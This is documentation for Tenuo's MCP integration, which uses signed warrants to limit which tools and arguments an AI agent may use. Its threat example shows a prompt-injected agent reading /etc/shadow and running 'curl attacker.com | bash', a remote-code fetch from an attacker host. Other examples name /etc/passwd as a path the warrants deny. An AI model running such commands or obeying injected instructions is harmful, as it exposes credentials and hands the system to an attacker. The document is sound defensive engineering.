---
title: "MCP Integration"
description: "Secure Model Context Protocol clients and servers with Tenuo warrants, argument constraints, and offline-verifiable authorization."
canonical_url: https://tenuo.ai/mcp
---

# MCP Integration

Tenuo provides full Model Context Protocol (MCP) integration with cryptographic authorization, both **client-side** (protecting outgoing tool calls) and **server-side** (verifying warrants inside tool handlers).

---

## Why Tenuo for MCP?

MCP exposes powerful capabilities — filesystem, database, code execution — to AI agents. Without guardrails, a prompt-injected agent has the same access as the human who launched it.

### The Threat

```
User: "Summarize /data/reports/q1.csv"

Agent (prompt-injected mid-task):
  → read_file("/etc/shadow")        ← credential theft
  → write_file("/data/reports/q1.csv", "malicious content")
  → execute_code("curl attacker.com | bash")
```

### With Tenuo

The warrant constrains what the agent can do, regardless of what the LLM decides:

```
Warrant grants:
  read_file(path=/data/reports/*)  TTL=5min

Agent (prompt-injected):
  → read_file("/etc/shadow")
    ✗ DENIED — path not under /data/reports/

  → write_file(...)
    ✗ DENIED — tool not in warrant

  → read_file("/data/reports/q1.csv")
    ✓ AUTHORIZED — path matches, PoP valid, TTL active
```

The agent only reaches tools and arguments the warrant allows. Even if the LLM is fully compromised, the blast radius is bounded.

### OAuth vs Warrants

MCP's native auth (OAuth) answers: **WHO is calling?**
Tenuo answers: **WHAT can they do right now?**

| Aspect | OAuth Token | Tenuo Warrant |
|--------|-------------|---------------|
| **Scope granularity** | Coarse (`files:read`) | Fine (`read_file(path=/data/x/*)`) |
| **Proof-of-Possession** | Optional (DPoP) | Mandatory |
| **Delegation** | No native chaining | Cryptographic attenuation chains |
| **Verification** | Requires introspection/JWKS | Stateless, self-contained |

OAuth tells you *who* is authenticated. Warrants constrain *what* they can do *with which arguments*.

---

## Prerequisites

```bash
uv pip install "tenuo[mcp]"       # Official MCP SDK + client/server helpers (Python ≥3.10)
uv pip install "tenuo[fastmcp]"   # Adds FastMCP (for TenuoMiddleware and @mcp.tool() examples)
```

For the full LangChain + MCP example:
```bash
uv pip install "tenuo[langchain,mcp]"
```

---

## Quick Start: 5-Minute End-to-End

This walkthrough creates a protected MCP server and client, demonstrates authorization succeeding and failing, and shows the full flow.

### Step 1: Create a Protected Server

```python
# server.py
from fastmcp import FastMCP
from tenuo import Authorizer, PublicKey
from tenuo.mcp import MCPVerifier, TenuoMiddleware

import os, sys

pub_hex = os.environ.get("TENUO_ISSUER_PUB", "")
if not pub_hex:
    print("Set TENUO_ISSUER_PUB to the hex-encoded issuer public key", file=sys.stderr)
    sys.exit(1)

authorizer = Authorizer(trusted_roots=[PublicKey.from_bytes(bytes.fromhex(pub_hex))])
verifier = MCPVerifier(authorizer=authorizer, require_warrant=True)

mcp = FastMCP("demo", middleware=[TenuoMiddleware(verifier)])

@mcp.tool()
async def read_file(path: str) -> str:
    """Read a file. Tenuo verifies the warrant before this runs."""
    return open(path).read()

if __name__ == "__main__":
    mcp.run(transport="stdio")
```

### Step 2: Call It with a Warrant

```python
# client.py
import asyncio
from tenuo import SigningKey, configure, mint, Capability, Subpath
from tenuo.mcp import SecureMCPClient

key = SigningKey.generate()
configure(issuer_key=key, trusted_roots=[key.public_key])

# Print the public key for the server
print("TENUO_ISSUER_PUB=" + bytes(key.public_key_bytes()).hex())

async def main():
    async with SecureMCPClient(
        "python", ["server.py"],
        inject_warrant=True,
        env={"TENUO_ISSUER_PUB": bytes(key.public_key_bytes()).hex()},
    ) as client:
        # This succeeds — path is under /data/
        async with mint(Capability("read_file", path=Subpath("/data"))):
            result = await client.tools["read_file"](path="/data/hello.txt")
            print("✓", result)

        # This fails — path is outside the warrant
        async with mint(Capability("read_file", path=Subpath("/data"))):
            try:
                await client.tools["read_file"](path="/etc/shadow")
            except Exception as e:
                print("✗ DENIED:", e)

asyncio.run(main())
```

### What Happens on the Wire

```
Client                                          Server
  │                                               │
  │  1. mint(Capability("read_file", path=…))     │
  │  2. Sign PoP: sign(key, "read_file",          │
  │       {"path": "/data/hello.txt"}, now())      │
  │                                               │
  │  ─── tools/call ─────────────────────────────►│
  │  {                                            │
  │    "name": "read_file",                       │
  │    "arguments": {"path": "/data/hello.txt"},  │
  │    "_meta": {                                 │
  │      "tenuo": {                               │
  │        "warrant": "<base64>",                 │
  │        "signature": "<base64>"                │
  │      }                                        │
  │    }                                          │
  │  }                                            │
  │                                               │
  │                    3. TenuoMiddleware runs:    │
  │                       ✓ Warrant signature OK  │
  │                       ✓ Issuer ∈ trusted_roots│
  │                       ✓ PoP valid for holder  │
  │                       ✓ path ⊆ /data/         │
  │                       ✓ TTL active            │
  │                                               │
  │                    4. Tool handler executes    │
  │  ◄─── result ────────────────────────────────│
```

Tool arguments are never modified — warrant metadata travels in `params._meta.tenuo`, the MCP spec's designated extension point.

---

## Integration Patterns

### Pattern 1: FastMCP + TenuoMiddleware (Recommended for Servers)

Register `TenuoMiddleware` on your FastMCP server. Every `tools/call` is verified before the handler runs. Denied calls return `isError` results with structured diagnostics — your tool code never executes for unauthorized requests.

```python
from fastmcp import FastMCP
from tenuo import Authorizer, PublicKey, CompiledMcpConfig, McpConfig
from tenuo.mcp import MCPVerifier, TenuoMiddleware

authorizer = Authorizer(trusted_roots=[PublicKey.from_bytes(root_pub)])
config = CompiledMcpConfig.compile(McpConfig.from_file("mcp-config.yaml"))
verifier = MCPVerifier(authorizer=authorizer, config=config)

mcp = FastMCP("my-server", middleware=[TenuoMiddleware(verifier)])

@mcp.tool()
async def read_file(path: str, maxSize: int = 4096) -> str:
    """Handler only runs if warrant allows read_file with this path."""
    return open(path).read(maxSize)
```

The middleware:
- Extracts warrant + PoP from `params._meta.tenuo` or the reserved `arguments._tenuo`
- Verifies the warrant chain, signature, constraints, and PoP
- Strips the authorization envelope before forwarding to the handler
- On failure, returns a tool result with `isError: true` whose `structuredContent.tenuo.code` is `-32001` (denied), `-32002` (approval required) or `-32602` (invalid params); it is not a JSON-RPC error response

Install the `tenuo[fastmcp]` extra, which pins FastMCP ≥3.2.1 (includes [hardened client parsing](https://github.com/PrefectHQ/fastmcp/pull/3778) of tool error results).

### Pattern 2: SecureMCPClient (Recommended for Clients)

Tenuo's own MCP client wraps the MCP SDK with automatic warrant injection, PoP signing, and tool discovery.

```python
from tenuo.mcp import SecureMCPClient
from tenuo import configure, mint, Capability, Subpath, SigningKey

key = SigningKey.generate()
configure(issuer_key=key, trusted_roots=[key.public_key])

# Stdio (local subprocess)
async with SecureMCPClient("python", ["server.py"], inject_warrant=True) as client:
    async with mint(Capability("read_file", path=Subpath("/data"))):
        result = await client.tools["read_file"](path="/data/file.txt")

# SSE (remote server, legacy transport)
async with SecureMCPClient(
    url="https://mcp.example.com/sse",
    transport="sse",
    inject_warrant=True,
) as client:
    ...

# StreamableHTTP (remote server, current transport)
async with SecureMCPClient(
    url="https://mcp.example.com/mcp",
    transport="http",
    headers={"Authorization": "Bearer <token>"},
    inject_warrant=True,
) as client:
    ...

# Gateway that drops params._meta (proxy/aggregator compatibility)
async with SecureMCPClient(
    url="https://gateway.example.com/mcp",
    transport="http",
    inject_warrant="argument",
) as client:
    ...
```

`inject_warrant="argument"` places the same envelope in the reserved `_tenuo`
tool argument. The PoP covers only the real tool arguments, excluding `_tenuo`.
`MCPVerifier` strips the carrier before constraint extraction or tool dispatch
and denies the request if `_meta.tenuo` and `_tenuo` are both present but differ.

On the server, use a middleware so tool signatures stay plain: `TenuoMiddleware`
on FastMCP, or `TenuoServerMiddleware` on the official SDK's `MCPServer`
(`mcp>=2`). Both verify the envelope from either carrier and remove it before
the SDK validates the arguments. A decorated tool cannot receive `_tenuo` as a
parameter itself: the SDK builds a pydantic model from the signature, and
pydantic rejects field names with a leading underscore. Only a raw `tools/call`
handler that reads `params.arguments` directly can pass the carrier to
`MCPVerifier.verify()` by hand.

```python
from mcp.server.mcpserver import MCPServer
from tenuo import Authorizer, PublicKey
from tenuo.mcp import MCPVerifier, TenuoServerMiddleware

verifier = MCPVerifier(authorizer=Authorizer(trusted_roots=[PublicKey.from_bytes(root_pub)]))
authorization = TenuoServerMiddleware(verifier)
mcp = MCPServer("app", middleware=[authorization])

@authorization.tool(mcp)
def read_file(path: str) -> str:
    return open(path).read()
```

`TenuoServerMiddleware` requires registration through `@authorization.tool(mcp)`
instead of `@mcp.tool()`. It uses the SDK's public decorator and forwards its
options, including `name="alias"`. Registration and guarding happen together,
so decorator order cannot leave the registered callback unguarded.
The guard runs after SDK argument validation and refuses to
execute if the final arguments differ from the verified request. Callers must
explicitly supply defaults and sign the exact final values. Added defaults,
coercions, transforming validators, changed argument names, nulls, and non-JSON
Python values fail closed; only the SDK's injected `Context` is excluded.
Keep protected effects out of validators and dependency resolvers and inside
the guarded function body. This check does not repeat verification or consume
the nonce twice.

For a **low-level `Server` only**, `TenuoServerMiddleware(verifier,
raw_handler=True)` permits an undecorated raw handler whose owner guarantees
that it executes the returned clean argument map unchanged. Never use that
option to bypass the guard on `MCPServer` tools.

### Pattern 3: MCPVerifier (Framework-Agnostic Server)

Use `MCPVerifier` directly when you're not using FastMCP — works with the raw MCP SDK or any custom server.

```python
from tenuo import Authorizer, PublicKey, CompiledMcpConfig, McpConfig
from tenuo.mcp import MCPVerifier

authorizer = Authorizer(trusted_roots=[PublicKey.from_bytes(root_pub)])
config = CompiledMcpConfig.compile(McpConfig.from_file("mcp-config.yaml"))
verifier = MCPVerifier(authorizer=authorizer, config=config)

# In your tool handler:
result = verifier.verify("read_file", {"path": path}, meta=request_meta)
result.raise_if_denied()
execute_tool(result.clean_arguments)

# Or use verify_or_raise for a one-liner:
clean = verifier.verify_or_raise("read_file", {"path": path}, meta=request_meta)
```

For optional warrant arguments, pass server-owned defaults to `verify()` (for
example, `defaults={"limit": 50}`), or provide a trusted `input_schema` that
declares them. These checks do not add defaults to `clean_arguments`; the
handler must use the same defaults. `SecureMCPClient` can check only defaults
the remote tool advertises. Neither it nor a standalone verifier can discover
an undocumented default inside the remote implementation. Keep security-relevant
arguments required when their effective defaults are unknown. See
[defaults at remote enforcement points](constraints.md#defaults-at-remote-enforcement-points).

### Pattern 4: Securing LangChain MCP Adapters

If you're already using `langchain-mcp-adapters`, wrap its tools with `guard_tools()`:

```python
from langchain_mcp_adapters.client import MultiServerMCPClient
from tenuo.langchain import guard_tools

async with MultiServerMCPClient({
    "fs": {"transport": "stdio", "command": "python", "args": ["server.py"]}
}) as client:
    mcp_tools = await client.get_tools()
    secure_tools = guard_tools(mcp_tools)
    # Use secure_tools in your LangChain agent
```

> **Note**: `SecureMCPClient` is Tenuo's own MCP client (Pattern 2).
> It is _not_ interchangeable with LangChain's `MultiServerMCPClient`.
> Use `guard_tools()` to protect LangChain adapter tools.

### Pattern 5: Gateway in Front of a Server You Don't Change

For a server you can't add middleware to (a third-party server, another
language, a container image), run `tenuo mcp gateway` in front of it. Clients
connect to the gateway; it verifies every tool call against your trusted roots
exactly as Pattern 1 does, forwards the allowed ones, and passes tool names and
schemas through unchanged.

```bash
pip install "tenuo[fastmcp]"
tenuo mcp gateway http://internal-server:8000/mcp \
    --root <root public key, hex or base64> \
    --listen 0.0.0.0:8080 \
    --key gateway.key --receipts receipts.jsonl
```

- The gateway trusts roots, not agents: a delegated child warrant verifies
  because its chain ends at the root and can only narrow.
- With `--receipts`, every decision over a presented warrant (allowed or
  refused) is signed with the gateway's own key (`--key`, created if missing)
  and appended to the file. Check it with `tenuo receipt chain receipts.jsonl`.
- Put the upstream where only the gateway can reach it (a private network or
  loopback). Otherwise callers can skip the gateway.
- The gateway keeps the caller's warrant and proof to itself: it removes them
  from the request it forwards, and passes other request metadata through.
- The gateway always enforces, whatever mode the SDK is configured with in the
  process that embeds it.
- An identical signed request is accepted again until its proof expires. Pass
  `--refuse-replays` in front of tools that change things; two identical calls
  within 30 seconds are then refused too.
- With `--receipts`, the gateway tries to write an allowed call's receipt before
  it forwards the call. A failed write does not stop the call: it is logged, the
  receipt stays in memory and is retried with the next call, and it is lost if
  the process exits first.

With a [local workspace](local-cli.md), pass `--home` instead of `--root`. The
gateway reads trusted issuers and the signed revocation list from the workspace
on every call, so `tenuo trust add` and `tenuo revocations add` take effect
without a restart, and `--key NAME` signs receipts with a workspace key:

```bash
tenuo mcp gateway http://internal-server:8000/mcp --home --key gateway
```

From Python, `tenuo.mcp.gateway.create_gateway(upstream, trusted_roots=[...])`
returns the FastMCP server, for embedding or other transports.

---

## Approval Gates

Warrants can embed **approval gates** that require human approval before a tool call proceeds. When a gate triggers, the server returns a structured error so clients can collect approvals and retry.

### How It Works

```
Client                              Server
  │  call_tool("transfer", ...)       │
  │──────────────────────────────────►│
  │                                   │ Warrant has approval gate
  │  ◄── -32002 + request_hash ──────│ for transfer > $10,000
  │                                   │
  │  collect_human_approval(...)      │
  │                                   │
  │  call_tool("transfer", ...,       │
  │    approvals=[signed_approval])   │
  │──────────────────────────────────►│
  │                                   │ ✓ Approval valid
  │  ◄── result ─────────────────────│ Transfer completes
```

### Server-Side

With `TenuoMiddleware`, approval gates work automatically. The middleware returns `-32002` with `request_hash` in `structuredContent.tenuo`. Without middleware:

```python
result = verifier.verify("transfer", arguments, meta=meta)
if result.is_approval_required:
    return {"jsonrpc": "2.0", "id": req_id, "error": result.to_jsonrpc_error()}

result.raise_if_denied()
execute_tool(result.clean_arguments)
```

### Client-Side

`SecureMCPClient` raises `MCPApprovalRequired` when the server returns `-32002`:

```python
from tenuo.mcp import MCPApprovalRequired

try:
    result = await client.call_tool("transfer", {"amount": 5000, "recipient": "acme"})
except MCPApprovalRequired as e:
    approval = collect_human_approval(e)  # app-specific UI flow
    result = await client.call_tool(
        "transfer",
        {"amount": 5000, "recipient": "acme"},
        approvals=[approval],
    )
```

### Denial Codes

`TenuoMiddleware` and `TenuoServerMiddleware` return denials as tool results with `isError: true`, the reason as text, and the code below in `structuredContent.tenuo.code` (with `request_hash`, `got`, `need` beside it). `SecureMCPClient` reads that block (raising `MCPApprovalRequired` for `-32002`). A raw handler that uses `MCPVerifier` directly can send the code as a JSON-RPC error with `result.to_jsonrpc_error()`, which puts the extra fields in `error.data`.

| Code | Meaning | Extra fields | Action |
|------|---------|--------------|--------|
| `-32602` | Invalid params (missing required extraction field) | — | Fix arguments |
| `-32001` | Access denied (constraint, expired, bad PoP, invalid approval) | — | Fix warrant or args |
| `-32002` | Approval retry (gate fired **or** insufficient multi-sig) | `request_hash` and/or `got` / `need` | Collect `SignedApproval`(s), re-submit with `_meta.tenuo.approvals` |

Both first-call gate hits and partial multi-sig use `-32002` so clients can share one retry branch. Distinguish partial multi-sig by presence of `got` / `need`. See [Human Approvals](approvals.md#signals-by-integration).

---

## Long-Running Tasks

The [MCP Tasks extension](https://github.com/modelcontextprotocol/ext-tasks) (`io.modelcontextprotocol/tasks`, SEP-2663) lets a server answer `tools/call` with a task handle. The client then follows the work with `tasks/get`, answers input with `tasks/update` and stops it with `tasks/cancel`. The extension leaves authorization of those calls to each server. Without a check, the `taskId` works as a bearer token: anyone who holds it can read the result, inject input or cancel the task.

Tenuo binds each task to the warrant that created it. A `tasks/*` request must present that warrant, held by the same key, with a fresh PoP over the method name and the request params.

```
Client                                    Server
  │  tools/call + _meta.tenuo              │
  │───────────────────────────────────────►│ verify warrant, start task
  │  ◄── resultType: "task", taskId ──────│ bind taskId → warrant id + holder
  │                                        │
  │  tasks/get {taskId} + _meta.tenuo      │
  │  (PoP over "tasks/get" + params)       │
  │───────────────────────────────────────►│ same warrant? same holder? PoP?
  │  ◄── status / result ─────────────────│
```

### Server-Side

`TenuoMiddleware` does this on FastMCP 4 with `fastmcp-tasks` (`pip install "fastmcp[tasks]"`). No extra setup is needed:

```python
from fastmcp import FastMCP
from fastmcp_tasks import TasksExtension
from tenuo.mcp import MCPVerifier, TenuoMiddleware

mcp = FastMCP("app", middleware=[TenuoMiddleware(verifier)])
mcp.add_extension(TasksExtension())

@mcp.tool(task=True)
async def crunch(dataset: str) -> str:
    ...
```

Bindings live in an in-memory store by default. When several processes serve the same tasks (FastMCP with a Redis backend, say), pass a shared `TaskBindingStore` with `TenuoMiddleware(verifier, task_bindings=store)`. `TaskBinding` has `task_id`, `warrant_id`, `holder` and `expires_at` for serializing.

The decision is made in the core (`tenuo_core.verify_task_request`). Other servers can call `MCPVerifier.verify_task_request(method, params, bindings=store)`, which also audits the decision like a tool call, with the method as the tool name. `inputResponses` are left out of audit events.

FastMCP 3 serves its older tasks protocol outside the middleware chain, so `TenuoMiddleware` cannot guard `tasks/*` there.

### Client-Side

Pass `tasks=True` (MCP SDK 2.x). The client then negotiates the 2026-07-28 protocol and advertises the extension. `call_tool` polls a tasked call to its result. `call_tool_task` returns a handle:

```python
async with SecureMCPClient(url=URL, transport="http", inject_warrant=True, tasks=True) as client:
    async with mint(Capability("crunch")):
        result = await client.call_tool("crunch", {"dataset": "q3"})   # polls to completion

        task = await client.call_tool_task("crunch", {"dataset": "q4"})
    status = await task.status()        # signed tasks/get
    await task.cancel()                 # signed tasks/cancel
```

The handle keeps the warrant chain and key that created the task, so it keeps working after the `mint` scope closes. When a task pauses for input, `wait()` raises `TaskInputRequired`; answer with `task.update({...})`. Clients that do not sign `tasks/*` requests, including FastMCP's own `Client`, are denied once they start polling a bound task.

### Rules

- **Same warrant, same holder.** The presented chain must contain the creating warrant, and its leaf must be held by the same key. A new warrant for the same key does not reach an existing task.
- **The warrant's TTL caps the task.** Once the creating warrant expires, the task cannot be reached. Issue it with a TTL that covers the task.
- **Each request is signed for itself.** A PoP for `tasks/get` does not cancel, and changing `inputResponses` breaks the signature. Proofs have one-second resolution, so the client never signs two task requests in the same second.
- **No task-id oracle.** An unknown task and someone else's task get the same `-32001` denial.
- **Rollout.** With `require_warrant=False`, a task created without a warrant is reachable without one. A bound task always needs its warrant.

Denials are JSON-RPC errors on the `tasks/*` request: `-32001` for access, `-32602` for malformed params or envelope, with `error.data.error_type` (`missing_signature`, `invalid_pop`, `invalid_warrant`, `task_not_accessible`, `replay`).

---

## MCP Configuration

Define how to extract constraints from MCP tool call arguments.

> With a config, `MCPVerifier` is closed-world, as without one: an argument (or nested key) that no rule reads is checked as an unknown field under its dotted path (`follow_symlinks`, `query.where`), which the warrant denies unless it allows unknown fields. When a rule's `default` is used because the argument is missing, the tool receives that default, so it runs with the value that was checked.

Defaults on wildcard or indexed body paths are denied when used because there is no unambiguous argument location at which to inject the checked value. Put defaults on ordinary object-field paths, or have the caller supply the value explicitly.

> This configuration defines **extraction**, not **policy**. It tells Tenuo where to find the arguments in the JSON-RPC call. The actual limits (which paths are allowed, what ranges are valid) are defined in the Warrant. See [Argument Extraction](./constraints#argument-extraction) for a deep dive.

### Extraction Sources

MCP tool calls provide an `arguments` JSON object. Use:

- **`from: body`** - Extract from arguments (recommended)
- **`from: literal`** - Use default value

**Don't use**: `from: path`, `from: query`, `from: header` (HTTP-only)

### Example Configuration

```yaml
# mcp-config.yaml
version: "1"

tools:
  read_file:
    description: "Read files from the filesystem"
    constraints:
      path:
        from: body
        path: "path"
        required: true
      max_size:
        from: body
        path: "maxSize"
        type: integer
        default: 1048576

  database_query:
    description: "Execute database queries"
    constraints:
      table:
        from: body
        path: "query.table"
        required: true
      operation:
        from: body
        path: "query.operation"
        required: true
        allowed_values: ["select", "insert", "update", "delete"]
      row_limit:
        from: body
        path: "query.limit"
        type: integer
        default: 100
```

### Automatic Extraction

When using `SecureMCPClient(config_path="...", register_config=True)`, extraction happens automatically during tool calls.

### Manual Extraction

If not using `SecureMCPClient`, extract constraints yourself:

```python
compiled = CompiledMcpConfig.compile(McpConfig.from_file("mcp-config.yaml"))
result = compiled.extract_constraints("read_file", arguments)
# result.constraints: {"path": "/var/log/app.log", "max_size": 524288}
```

### Nested Paths and Wildcards

```yaml
constraints:
  table:
    from: body
    path: "query.table"       # Extracts arguments.query.table

  item_ids:
    from: body
    path: "items.*.id"        # Extracts all item IDs (returns list)
```

Wildcard extraction returns a list. Use compatible constraints: `OneOf`, `NotOneOf`, or `CEL`.

---

## Warrant Propagation

To enable end-to-end authorization where the server verifies the warrant, set `inject_warrant=True`:

```python
async with SecureMCPClient(..., inject_warrant=True) as client:
    await client.tools["read_file"](path="/tmp/test.txt")
```

Tenuo sends warrant metadata via `params._meta.tenuo`:

```json
{
  "name": "read_file",
  "arguments": {"path": "/data/file.txt"},
  "_meta": {
    "tenuo": {
      "warrant": "<base64>",
      "signature": "<base64>",
      "approvals": ["<base64>", ...]
    }
  }
}
```

The `warrant` field accepts either a single base64-encoded warrant (for root warrants issued directly by a trusted root) or a **WarrantStack** — the full delegation chain encoded as a CBOR array. See [Multi-Agent Delegation](#advanced-multi-agent-delegation) below.

For gateways that strip `_meta`, set `inject_warrant="argument"`. This sends
the envelope as the reserved `arguments._tenuo` field instead. The server
removes `_tenuo` before verification and dispatch, and the PoP covers the tool
arguments without that field.

---

## Security Best Practices

### 1. Use Short TTLs

MCP tools are often high-risk (filesystem, database). Use short TTLs:

```python
warrant = (Warrant.mint_builder()
    .capability("read_file", path=Subpath("/var/log"))
    .holder(key.public_key)
    .ttl(300)  # 5 minutes
    .mint(key))
```

### 2. Narrow Constraints

```python
# Too broad — agent can read anything
constraints = {"path": Wildcard()}

# Specific — agent can only read under /var/log
constraints = {"path": Subpath("/var/log")}
```

### 3. Validate Configuration

```python
compiled = CompiledMcpConfig.compile(config)
warnings = compiled.validate()
for warning in warnings:
    print(warning)
```

### 4. Payload Size Limits (DoS Prevention)

`MCPVerifier` enforces size limits on incoming `_meta.tenuo` payloads before decoding:

| Field | Limit |
|-------|-------|
| `warrant` (base64) | 64 KB |
| `signature` (base64) | 4 KB |
| Each `approvals[]` entry | 8 KB |
| `approvals` count | 64 |

Oversized payloads are rejected with `-32602` (invalid params). These are core
limits; adapter constants cannot raise them. Apply request-body limits at your
HTTP/stdio gateway too, before the framework constructs a host object.

Argument JSON is capped at 256 KiB before the core parses it. During traversal,
the core allows at most 4,096 values (including containers), 64 KiB of aggregate
decoded string/key bytes (a single string or key may use all of it), and 256
entries per container.
The root object is depth zero; values may reach depth nine. Limits are checked
while building the tree, not after allocating the complete result.

### 5. Replay Protection

`MCPVerifier` rejects a repeated PoP signature only when it has a nonce store: pass `nonce_store=NonceStore(...)` (a shared backend such as Redis when you run several servers) or call `tenuo.nonce.enable_default_nonce_store()` at startup. Without one, an identical envelope can be replayed until its PoP window closes. The PoP covers the warrant, tool, arguments and a 30-second time window, so two legitimate identical calls in the same window produce the same signature; with a nonce store the second is rejected as a replay. Enable it for tools with side effects, and expect callers to vary arguments (or wait) when they repeat such a call.

Configure shared nonce namespaces before serving: every client must agree on the retention floor, PoP bucket size, and `max_clock_skew_seconds`. Retention must cover the longest verifier PoP interval plus that clock budget. New stores default to 210 seconds (150 seconds of PoP validity plus a 60-second budget). The budget bounds clock disagreement and adjustments across verifiers and expiry backends; if every participating clock stays within S seconds of UTC, allow at least 2*S seconds. Keep actual clocks within the declared bound. Wider verifier configurations cannot consume the reserved margin. The retention floor is an elapsed-time guarantee. [Redis expiry follows its wall clock](https://redis.io/docs/latest/commands/expire/), so the Redis example adds another clock-budget margin to cache TTLs to preserve that floor during a bounded forward adjustment.


Nonce backends must implement atomic owner-aware `reserve` and `release` operations as well as `check_and_record`. Admission uses a fresh owner token, so a failed insert reply can be cleaned up without deleting another caller's nonce. If the backend also fails during cleanup, the nonce remains reserved until expiry and the request stays denied.

### Envelope and argument contract

The Rust core owns `_meta.tenuo` framing, base64 and decoding. The Rust SDK's
MCP decoder delegates to the same implementation. Producers write standard
padded base64; consumers also accept URL-safe base64 and line-wrapped tokens.
Missing or null `approvals` means no approvals. A present approval list must
contain only strings; malformed entries are rejected, never filtered out.
Decoding an approval token does not establish that it authorizes the request.

Adapters capture argument JSON once. Proof verification and execution use
that snapshot, including nested values, even if the caller's object changes
during replay admission. Null remains part of the proof. Legacy callers that
stripped null must upgrade and re-sign the actual arguments; there is no
null-stripping verification fallback. Non-string Python keys are rejected,
not converted into potentially colliding strings.

Core numbers use signed 64-bit integers and finite IEEE-754 binary64 values.
Integral floating values within the integer range have the same proof as
integers (`1.0` and `1`, including signed zero). Python integer inputs must fit
in i64. For exact integers crossing JavaScript hosts, stay within the safe
integer range or encode identifiers as strings. Different host number types
are not distinct authority: tools must not treat `1` and `1.0` as different
privileges. NaN and infinity are not supported as argument JSON numbers.

`verify_meta_pop` (Python/Rust) and `verifyMetaPop` (WASM) check **only the
holder proof**. Their old `verify_meta` / `verifyMeta` names remain compatibility
aliases. None checks trusted roots, chain validity, expiry, constraints,
approvals or replay. Use `MCPVerifier`, `tenuo.mcp.verify`/`handler`, or the Rust
`Authorizer`/`Guard` to authorize execution.

The shared cases in `tests/vectors/tenuo-meta-conformance.json` are consumed by
Rust, Python and TypeScript. They cover proof equivalence and tampering,
escaped duplicate keys, numeric boundaries, nested nulls, malformed envelopes,
and a delegated chain with an approval. The fixed timestamp tests codec/PoP
conformance, not whether the historical fixture grants authority today.

---

## Error Handling

`MCPVerifier.verify()` returns argument-conversion and resource-limit failures
as denial results and emits them through the same audit path as other denials.
Boundary `error_type` values include `invalid_arguments`, `payload_too_large`,
`malformed_envelope`, and `invalid_pop`. Invalid argument denials contain no
argument values or parser exception text. Hosts should branch on codes rather
than parsing human-readable messages.

MCP integration uses typed `TenuoError` exceptions with canonical wire codes:

```python
from tenuo.exceptions import (
    TenuoError,
    ToolNotAuthorized,
    ConstraintViolation,
    ConfigurationError,
)

try:
    result = await client.call_tool("read_file", {"path": "/etc/passwd"})
except ConstraintViolation as e:
    print(f"Constraint failed: {e}")
    print(f"Wire code: {e.get_wire_code()}")  # 1501
except ConfigurationError as e:
    print(f"Config error: {e}")
except TenuoError as e:
    print(f"Authorization failed: {e.to_dict()}")
```

### Common Errors

| Error | Wire Code | Cause | Fix |
|-------|-----------|-------|-----|
| `ToolNotAuthorized` | 1500 | Tool not in warrant | Add tool to warrant |
| `ConstraintViolation` | 1501 | Argument violates constraint | Request within bounds |
| `ConfigurationError` | 1201 | Not connected / extraction failed | Use `async with` or check config |
| `ExpiredError` | 1300 | TTL exceeded | Request fresh warrant |

See [wire format specification](./spec/wire-format-v1#appendix-a-error-code-reference) for the complete list.

---

## Troubleshooting

### Extraction Errors

**Problem**: `ExtractionError: field 'path' not found`

**Solution**: Check MCP arguments match config:

```python
# Config expects:
path: "path"

# MCP call must have:
arguments = {"path": "/var/log/app.log"}
```

### Authorization Denied

**Problem**: `AuthorizationDenied: path is not contained in allowed directory`

**Solution**: Check warrant constraints match extracted values:

```python
# Warrant allows:
constraints = {"path": Subpath("/var/log")}

# MCP call sends:
arguments = {"path": "/etc/passwd"}  # Not under /var/log — denied

# Fix: narrow the call or broaden the warrant
```

### Type Mismatches

**Problem**: `TypeError: expected integer, got string`

**Solution**: Specify type in config:

```yaml
max_size:
  from: body
  path: "maxSize"
  type: integer  # ← Add this
```

---

## Advanced: Multi-Agent Delegation

Delegation produces a **chain** of warrants — each child is cryptographically linked to its parent via `parent_hash = SHA-256(parent.payload)`. The child can only **narrow** the parent's scope (tools, constraints, TTL), never widen it; Rust enforces this at creation time.

```python
from tenuo import (
    SigningKey, Warrant, Subpath, Authorizer,
    encode_warrant_stack, decode_warrant_stack_base64,
)

control_key      = SigningKey.generate()  # issuer / control plane
orchestrator_key = SigningKey.generate()  # orchestrator agent
worker_key       = SigningKey.generate()  # worker agent

# 1. Control plane mints root warrant for orchestrator
root_warrant = (Warrant.mint_builder()
    .capability("read_file", path=Subpath("/data"))
    .capability("database_query", table=Subpath("/data"))
    .holder(orchestrator_key.public_key)
    .ttl(3600)
    .mint(control_key))

# 2. Orchestrator attenuates for worker (read-only, narrower path)
worker_warrant = (root_warrant.grant_builder()
    .capability("read_file", path=Subpath("/data/reports"))
    .holder(worker_key.public_key)
    .ttl(1800)
    .grant(orchestrator_key))  # orchestrator signs (proves they hold parent)

# 3. Worker sends the full chain as a WarrantStack
chain = [root_warrant, worker_warrant]
stack_b64 = encode_warrant_stack(chain)  # single base64 blob

# 4. Server verifies the full chain
authorizer = Authorizer(trusted_roots=[control_key.public_key])
decoded = decode_warrant_stack_base64(stack_b64)

import time
pop = worker_warrant.sign(worker_key, "read_file",
                          {"path": "/data/reports/q1.csv"}, int(time.time()))
authorizer.check_chain(
    decoded, "read_file", {"path": "/data/reports/q1.csv"},
    signature=bytes(pop),
)
# ✓ root.issuer ∈ trusted_roots
# ✓ worker.issuer == root.holder (delegation authority)
# ✓ worker.parent_hash == SHA-256(root.payload)
# ✓ worker capabilities ⊆ root capabilities
# ✓ PoP valid for worker_key
```

On the wire, the worker sends `stack_b64` in `_meta.tenuo.warrant`. `Authorizer.check_chain` verifies the entire path from root to leaf in one call.

> **Important:** An orphaned child warrant (sent without its parent chain) will be rejected — the server cannot verify the delegation path. Always send the full `WarrantStack` containing every warrant from root to leaf.

**Client-side with `chain_scope`:** When using `SecureMCPClient` with `inject_warrant=True`, set the parent chain via `chain_scope` so the client encodes the full `WarrantStack` automatically:

```python
from tenuo import chain_scope, warrant_scope, key_scope

with chain_scope([root_warrant]):
    with warrant_scope(worker_warrant):
        with key_scope(worker_key):
            result = await client.tools["read_file"](path="/data/reports/q1.csv")
```

---

## Advanced: Manual Authorization

For fine-grained control or Python < 3.10, you can manually define constraints and authorize calls without `SecureMCPClient` or `MCPVerifier`.

```python
from tenuo import McpConfig, CompiledMcpConfig, Authorizer, SigningKey, Warrant, Subpath, Range

# 1. Load MCP configuration
config = McpConfig.from_file("mcp-config.yaml")
compiled = CompiledMcpConfig.compile(config)

# 2. Create warrant
control_key = SigningKey.generate()
warrant = (Warrant.mint_builder()
    .capability("read_file",
        path=Subpath("/var/log"),
        max_size=Range.max_value(1024 * 1024))
    .holder(control_key.public_key)
    .ttl(3600)
    .mint(control_key))

# 3. Handle MCP tool call
